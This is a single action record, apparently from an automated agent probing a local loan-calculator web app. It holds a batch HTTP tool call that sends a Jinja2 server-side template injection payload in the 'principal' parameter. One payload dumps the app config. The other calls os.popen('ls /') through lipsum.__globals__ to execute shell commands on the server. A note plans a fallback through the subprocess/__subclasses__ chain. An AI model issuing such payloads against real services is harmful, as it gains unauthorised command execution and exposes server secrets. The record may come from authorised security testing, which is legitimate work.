# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若命令不可达则改试 subprocess/__subclasses__ 链","directly_call_identifier":"ssti_rce_chain_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32890","concurrent":2,"delay-seconds":0,"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.atZ0Ow.5F6h7p9N-FTxPFTJH-hjqoggkBo","https":"auto","max-body-size":8192,"method":"GET","paths":"/total_loan_payments?principal=%7B%7B%20config%20%7D%7D\u0026payment=100\u0026term=60\n/total_loan_payments?principal=%7B%7B%20lipsum.__globals__%5B%27os%27%5D.popen%28%27ls%20/%27%29.read%28%29%20%7D%7D\u0026payment=100\u0026term=60","redirect-times":0,"timeout":10}}
```

